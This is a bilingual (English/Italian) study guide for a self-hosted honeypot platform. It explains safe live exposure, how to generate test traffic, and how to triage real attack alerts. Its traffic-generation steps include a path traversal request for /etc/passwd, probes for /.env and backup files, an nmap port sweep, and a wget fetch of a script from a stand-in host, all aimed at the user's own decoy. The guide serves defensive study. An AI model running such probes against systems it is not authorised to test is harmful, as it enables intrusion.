# Study guide: learning from real attacks / Guida allo studio con attacchi reali

> Safety first / Sicurezza prima di tutto — English first, Italian below (`## Italiano`).

## English

This guide takes you from a running installation to a repeatable study routine with **real** attack data. It assumes `./install.sh` already finished (see the [README](../README.md)).

**Rules that never change**
- Use a dedicated host that holds none of your data and that you are allowed to run a honeypot on (see [DEPLOYMENT.md](DEPLOYMENT.md)).
- Never type real passwords into a decoy. Never "hack back". Do not publish raw telemetry: source IPs are personal data ([PRIVACY.md](PRIVACY.md)).
- The decoys record or emulate commands; they never execute them ([SENSOR_ISOLATION.md](SENSOR_ISOLATION.md)). Treat everything captured as hostile data.

### Phase 0 — Pick your mode (5 min)

| Mode | Data | Command |
|---|---|---|
| Local | none until you generate some | already running (decoys on `127.0.0.1`) |
| Lab LAN | traffic you generate from another machine of yours | `./aegisctl live enable` on the lab host |
| Internet (e.g. an empty OVH VPS) | real attacks, usually within minutes | follow the *Empty VPS runbook* in [DEPLOYMENT.md](DEPLOYMENT.md), then `./aegisctl live enable` |

### Phase 1 — Go live safely (10 min)

The installer leaves live exposure off. On a supported dedicated Linux host, the authenticated dashboard’s **Start real capture** runs the preflight automatically with the host agent installed. It proceeds only when mandatory checks succeed. Use **Stop real capture** to return to local-only mode. The terminal alternative is below; it performs the same safeguards. Neither verifies the upstream network/firewall or substitutes for isolation.

```bash
./aegisctl live check      # read-only audit: keys, console privacy, egress guard, disk, port conflicts
./aegisctl live enable     # installs the egress guard (sudo), exposes the decoys, verifies, prints the firewall table
./aegisctl live status     # what listens where
./aegisctl live disable    # back to loopback-only whenever you want
```
`live enable` refuses to continue if the console would be reachable from outside, if a decoy port is taken, or if the egress guard cannot be installed; it rolls back if the final verification fails. Add `--ssh-22` only after your real `sshd` has been moved off port 22 (the check tells you). Open on the provider firewall exactly the ports printed by `live enable`, **never** the console port. Read the console through the tunnel: `ssh -L 8600:127.0.0.1:8600 USER@SERVER`, then open <http://127.0.0.1:8600>.

Add context: `./aegisctl geoip install-dbip --accept-license` (map points, ASN). Turn **off** "Simulation data" in the top bar so you only see real telemetry.

### Phase 2 — Your first hour: generate known traffic from a machine you own

Replace `HONEYPOT` with the host IP. Use only made-up credentials.

```bash
ssh -p 2222 admin@HONEYPOT                              # try ~6 wrong passwords → multiple_auth_failures
for p in / /admin /login /.env /wp-login.php /phpmyadmin /backup.zip /server-status; do curl -s -o /dev/null http://HONEYPOT:8080$p; done   # web_scanning (≥ 8 paths)
curl -s "http://HONEYPOT:8080/../../etc/passwd" --path-as-is -o /dev/null            # path_traversal_sequence needs ≥ 3 such requests
nmap -Pn -p 2222,8080,2121,2323,2525,6379,3306,445 HONEYPOT                         # rapid_port_sequence (≥ 5 ports in 2 min)
```
Inside the SSH decoy shell type `whoami`, `uname -a`, then `wget http://example.invalid/x.sh` → `download_attempt`. Within seconds you should see the events in **Dashboard**, the alerts in **Alerts**. Thresholds are documented in [DETECTIONS.md](DETECTIONS.md); if an alert does not fire, you are probably below the threshold.

### Phase 3 — Study routine with real data (30 min/day)

1. **Dashboard** — widen the window to 24 h/7 d. Which countries, ASNs, ports and usernames dominate? Which service gets the most noise?
2. **Alerts** — take new alerts one by one: *acknowledge → investigating → closed*, set a **disposition** (true positive / false positive / benign) and write a note. Real internet noise is mostly scanners and credential stuffing: practise telling opportunistic from targeted behaviour.
3. **Investigation** — open an event, then the source IP profile and the session timeline. Keep the four evidence classes apart: *observed*, *enrichment*, *derived*, *hypothesis* ([INVESTIGATION.md](INVESTIGATION.md)).
4. **IOC** — list URLs/domains/hashes extracted from commands and payloads. Never visit or execute them. Exported CSV is formula-safe.
5. **Relationships** — find the same credential fingerprint or payload hash across several IPs (`credential_reuse`).
6. **Cases and report** — group related evidence in a Case and export a Markdown/JSON report ([CASE_MANAGEMENT.md](CASE_MANAGEMENT.md), [REPORTING.md](REPORTING.md)).
7. **Map** — click a point to focus the source IP; use replay to see waves over time. A GeoIP position is approximate context, not identity or attribution.

### Exercises

| # | Goal | What to do | Success criterion |
|---|---|---|---|
| 1 | Telemetry basics | Phase 2 commands | each rule above produces an alert with linked evidence |
| 2 | Triage | Close 10 real alerts with disposition + note | a short written rationale for every false positive |
| 3 | Credential study | Dashboard → usernames/passwords | list the top 10 usernames and say which service they target |
| 4 | Session story | Reconstruct one SSH session from first packet to last command | one-paragraph timeline using only observed evidence |
| 5 | Pivoting | From one IOC to every IP and session that carried it | graph path between two sessions |
| 6 | Campaign vs noise | Compare 3 sources hitting the same paths | a case that states what is known, inferred and unknown |
| 7 | Detection tuning | Read [DETECTIONS.md](DETECTIONS.md); change a threshold via `AEGIS_DETECTION_RULES_JSON` | before/after alert counts for the same window |
| 8 | Coverage | `GET /api/v1/detections/coverage` | list which ATT&CK techniques are covered and which are not |

### Weekly care
`./aegisctl status` (restart loops), `./aegisctl backup`, `df -h`, OS updates. Stop live exposure before `./aegisctl update`. Rotate keys with `./aegisctl rotate-keys` after any suspected compromise. If you stop the study: `./aegisctl live disable`, then `./aegisctl stop`; delete the server or wipe `data` when you no longer need it.

### Limits
Real-attack mode was verified here with simulated Docker/firewall tooling, not on an Internet-facing host. Results on your server may reveal provider-specific issues: report them from `./aegisctl doctor` output (never paste `.env`).

---

## Italiano

Questa guida porta da un'installazione funzionante a una routine di studio ripetibile con dati di attacco **reali**. Presuppone che `./install.sh` sia terminato (vedi [README.it.md](../README.it.md)).

**Regole che non cambiano**
- Usa un host dedicato, senza tuoi dati, dove ti è consentito gestire un honeypot ([DEPLOYMENT.md](DEPLOYMENT.md)).
- Non digitare mai password vere in un decoy. Mai "hack back". Non pubblicare telemetria grezza: gli IP sono dati personali ([PRIVACY.md](PRIVACY.md)).
- I decoy registrano o emulano i comandi, non li eseguono ([SENSOR_ISOLATION.md](SENSOR_ISOLATION.md)). Tratta tutto ciò che viene catturato come dato ostile.

### Fase 0 — Scegli la modalità (5 min)

| Modalità | Dati | Comando |
|---|---|---|
| Locale | nessuno finché non ne generi | già attiva (decoy su `127.0.0.1`) |
| LAN di laboratorio | traffico generato da un'altra tua macchina | `./aegisctl live enable` sull'host di laboratorio |
| Internet (es. VPS OVH vuoto) | attacchi reali, di solito in pochi minuti | segui il *Runbook per VPS vuoto* in [DEPLOYMENT.md](DEPLOYMENT.md), poi `./aegisctl live enable` |

### Fase 1 — Attiva la cattura reale in sicurezza (10 min)

L’installer lascia l’esposizione reale disattivata. Su un host Linux dedicato supportato, il pulsante **Avvia cattura reale** nella dashboard autenticata esegue automaticamente le verifiche con l’agente sull’host installato. Procede solo se i controlli obbligatori vengono superati. Usa **Ferma cattura reale** per tornare alla modalità solo locale. L’alternativa da terminale, sotto, applica le stesse salvaguardie. Nessuno dei due verifica rete e firewall a monte o sostituisce l’isolamento.

```bash
./aegisctl live check      # audit in sola lettura: chiavi, console privata, egress guard, disco, conflitti di porte
./aegisctl live enable     # installa l'egress guard (sudo), espone i decoy, verifica, stampa la tabella firewall
./aegisctl live status     # cosa ascolta dove
./aegisctl live disable    # torna al solo loopback quando vuoi
```
`live enable` si rifiuta di procedere se la console risulterebbe raggiungibile dall'esterno, se una porta dei decoy è occupata o se l'egress guard non si installa; fa rollback se la verifica finale fallisce. Aggiungi `--ssh-22` solo dopo aver spostato il tuo vero `sshd` fuori dalla 22 (il check te lo dice). Apri sul firewall del provider esattamente le porte stampate da `live enable`, **mai** la porta della console. Leggi la console dal tunnel: `ssh -L 8600:127.0.0.1:8600 UTENTE@SERVER`, poi apri <http://127.0.0.1:8600>.

Aggiungi contesto: `./aegisctl geoip install-dbip --accept-license` (punti sulla mappa, ASN). **Disattiva** «Dati di simulazione» nella barra in alto per vedere solo telemetria reale.

### Fase 2 — La prima ora: genera traffico noto da una macchina tua

Sostituisci `HONEYPOT` con l'IP dell'host. Usa solo credenziali inventate.

```bash
ssh -p 2222 admin@HONEYPOT                              # prova ~6 password sbagliate → multiple_auth_failures
for p in / /admin /login /.env /wp-login.php /phpmyadmin /backup.zip /server-status; do curl -s -o /dev/null http://HONEYPOT:8080$p; done   # web_scanning (≥ 8 percorsi)
curl -s "http://HONEYPOT:8080/../../etc/passwd" --path-as-is -o /dev/null            # path_traversal_sequence richiede ≥ 3 richieste così
nmap -Pn -p 2222,8080,2121,2323,2525,6379,3306,445 HONEYPOT                         # rapid_port_sequence (≥ 5 porte in 2 min)
```
Nella shell del decoy SSH scrivi `whoami`, `uname -a`, poi `wget http://example.invalid/x.sh` → `download_attempt`. In pochi secondi vedi gli eventi in **Dashboard** e gli alert in **Alert**. Le soglie sono in [DETECTIONS.md](DETECTIONS.md): se un alert non scatta, probabilmente sei sotto soglia.

### Fase 3 — Routine di studio con dati reali (30 min/giorno)

1. **Dashboard** — allarga la finestra a 24 h/7 g. Quali paesi, ASN, porte e username dominano? Quale servizio riceve più rumore?
2. **Alert** — prendi in carico gli alert nuovi uno a uno: *preso in carico → in investigazione → chiuso*, imposta l'**esito** (vero/falso positivo/benigno) e scrivi una nota. Il rumore di Internet è in gran parte scanner e credential stuffing: esercitati a distinguere comportamento opportunistico e mirato.
3. **Investigazione** — apri un evento, poi il profilo dell'IP sorgente e la timeline della sessione. Tieni separate le quattro classi di evidenza: *osservata*, *enrichment*, *derivata*, *ipotesi* ([INVESTIGATION.md](INVESTIGATION.md)).
4. **IOC** — elenca URL/domini/hash estratti da comandi e payload. Non visitarli né eseguirli. Il CSV esportato è sicuro per i fogli di calcolo.
5. **Relazioni** — trova la stessa impronta di credenziale o lo stesso hash di payload su più IP (`credential_reuse`).
6. **Casi e report** — raggruppa le evidenze in un Caso ed esporta un report Markdown/JSON ([CASE_MANAGEMENT.md](CASE_MANAGEMENT.md), [REPORTING.md](REPORTING.md)).
7. **Mappa** — clicca un punto per concentrarti sull'IP sorgente; usa il replay per vedere le ondate nel tempo. Una posizione GeoIP è contesto approssimato, non identità né attribuzione.

### Esercizi

| # | Obiettivo | Cosa fare | Criterio di riuscita |
|---|---|---|---|
| 1 | Basi della telemetria | Comandi della Fase 2 | ogni regola produce un alert con evidenze collegate |
| 2 | Triage | Chiudi 10 alert reali con esito + nota | breve motivazione scritta per ogni falso positivo |
| 3 | Studio delle credenziali | Dashboard → username/password | i 10 username principali e il servizio che prendono di mira |
| 4 | Storia di una sessione | Ricostruisci una sessione SSH dal primo pacchetto all'ultimo comando | timeline in un paragrafo con sole evidenze osservate |
| 5 | Pivot | Da un IOC a tutti gli IP e le sessioni che lo portano | percorso nel grafo tra due sessioni |
| 6 | Campagna o rumore | Confronta 3 sorgenti che colpiscono gli stessi percorsi | un caso che distingue noto, inferito e ignoto |
| 7 | Tuning delle detection | Leggi [DETECTIONS.md](DETECTIONS.md); cambia una soglia con `AEGIS_DETECTION_RULES_JSON` | numero di alert prima/dopo sulla stessa finestra |
| 8 | Copertura | `GET /api/v1/detections/coverage` | elenco delle tecniche ATT&CK coperte e non coperte |

### Manutenzione settimanale
`./aegisctl status` (riavvii in loop), `./aegisctl backup`, `df -h`, aggiornamenti dell'OS. Ferma l’esposizione reale prima di `./aegisctl update`. Ruota le chiavi con `./aegisctl rotate-keys` dopo qualsiasi sospetto di compromissione. Per chiudere lo studio: `./aegisctl live disable`, poi `./aegisctl stop`; elimina il server o cancella `data` quando non serve più.

### Limiti
La modalità attacchi reali è stata verificata qui con strumenti Docker/firewall simulati, non su un host esposto a Internet. Sul tuo server possono emergere particolarità del provider: segnalale con l'output di `./aegisctl doctor` (mai incollare `.env`).
